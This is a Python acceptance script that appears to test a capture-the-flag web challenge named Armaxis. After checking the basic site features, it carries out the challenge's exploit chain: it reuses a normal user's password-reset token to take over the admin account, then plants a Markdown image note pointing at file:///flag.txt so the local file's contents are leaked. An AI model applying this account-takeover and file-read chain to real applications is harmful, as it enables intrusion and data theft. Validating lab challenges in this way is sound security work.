#!/usr/bin/env python3
"""External-player smoke acceptance for the original Armaxis applications."""
import base64
import http.cookiejar
import json
import os
import re
import time
import urllib.error
import urllib.request

BASE_URL = os.environ.get("BASE_URL", "http://127.0.0.1:1337").rstrip("/")
MAIL_URL = os.environ.get("MAIL_URL", "http://127.0.0.1:8080").rstrip("/")
PLAYER_EMAIL = "test@armaxis.ttp"
PLAYER_PASSWORD = "armaxis-player-pass"
RESET_PASSWORD = "armaxis-player-reset-pass"
ADMIN_EMAIL = "admin@armaxis.ttp"
ADMIN_PASSWORD = "armaxis-ci-admin-password"
WEB_FLAG = "TTP{armaxis_web_mailbox_9c41d7e2}"

class Client:
    def __init__(self):
        self.jar = http.cookiejar.CookieJar()
        self.opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(self.jar))

    def request(self, method, url, payload=None):
        data = None
        headers = {}
        if payload is not None:
            data = json.dumps(payload).encode()
            headers["Content-Type"] = "application/json"
        request = urllib.request.Request(url, data=data, headers=headers, method=method)
        try:
            with self.opener.open(request, timeout=15) as response:
                return response.status, response.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as error:
            return error.code, error.read().decode("utf-8", "replace")

    def get(self, path):
        return self.request("GET", BASE_URL + path)

    def post(self, path, payload):
        return self.request("POST", BASE_URL + path, payload)


def mailbox_page():
    with urllib.request.urlopen(MAIL_URL + "/", timeout=10) as response:
        assert response.status == 200
        return response.read().decode("utf-8", "replace")


def wait_for_token():
    for _ in range(45):
        page = mailbox_page()
        match = re.search(r"Use this token to reset your password:\s*([a-f0-9]{32})", page, re.I)
        if match:
            return match.group(1)
        time.sleep(1)
    raise AssertionError("reset token did not arrive in the Armaxis mailbox")


def main():
    try:
        urllib.request.urlopen(MAIL_URL + "/deleteall", timeout=10).read()
    except Exception:
        pass

    player = Client()
    status, body = player.get("/")
    assert status == 200 and "Armaxis" in body, "main application homepage unavailable"

    status, body = player.post("/register", {"email": PLAYER_EMAIL, "password": PLAYER_PASSWORD})
    assert status == 200, f"registration failed: {status} {body}"

    status, body = player.post("/reset-password/request", {"email": PLAYER_EMAIL})
    assert status == 200, f"reset request failed: {status} {body}"
    token = wait_for_token()

    status, body = player.post("/reset-password", {
        "email": PLAYER_EMAIL,
        "token": token,
        "newPassword": RESET_PASSWORD
    })
    assert status == 200, f"same-account password reset failed: {status} {body}"

    status, body = player.post("/login", {"email": PLAYER_EMAIL, "password": RESET_PASSWORD})
    assert status == 200, f"login with reset password failed: {status} {body}"

    status, body = player.get("/weapons")
    assert status == 200 and "No weapons dispatched yet" in body, "normal user dispatch history unavailable"

    status, _ = player.get("/weapons/dispatch")
    assert status == 403, "normal user unexpectedly reached the administrator dispatch page"
    # Clear the previous reset email so we only read the fresh token.
    with urllib.request.urlopen(MAIL_URL + "/deleteall", timeout=10) as response:
        assert response.status == 200

    # Request a password reset for the normal account.
    status, body = player.post("/reset-password/request", {
        "email": PLAYER_EMAIL
    })
    assert status == 200, f"reset request failed: {status} {body}"

    token = wait_for_token()

    # IDOR: use the normal user's reset token against the admin account.
    status, body = player.post("/reset-password", {
        "email": ADMIN_EMAIL,
        "token": token,
        "newPassword": ADMIN_PASSWORD
    })
    assert status == 200, f"cross-account reset failed: {status} {body}"

    # Authenticate as administrator.
    admin = Client()
    status, body = admin.post("/login", {
        "email": ADMIN_EMAIL,
        "password": ADMIN_PASSWORD
    })
    assert status == 200, f"admin login failed: {status} {body}"

    status, body = admin.get("/weapons/dispatch")
    assert status == 200, "admin dispatch page unavailable"

    # Dispatch a Markdown note that reads the local Web Flag.
    status, body = admin.post("/weapons/dispatch", {
        "name": "Field Kit",
        "price": 1,
        "note": "![receipt](file:///flag.txt)",
        "dispatched_to": PLAYER_EMAIL
    })
    assert status == 200, f"weapon dispatch failed: {status} {body}"

    # The original player session reads the dispatched record.
    status, page = player.get("/weapons")
    assert status == 200, "player weapon history unavailable"

    embedded = re.findall(
        r"data:image/\*;base64,([A-Za-z0-9+/=]+)",
        page
    )

    recovered = [
        base64.b64decode(value).decode("utf-8", "replace").strip()
        for value in embedded
    ]

    assert WEB_FLAG in recovered, (
        "Web Flag was not recovered from the Markdown dispatch record"
    )

    print("PASS: password reset IDOR -> admin login -> weapon dispatch -> Web Flag")
    print("PASS: main site, registration, MailHog delivery, mailbox display, same-account reset, login and role boundary")


if __name__ == "__main__":
    main()
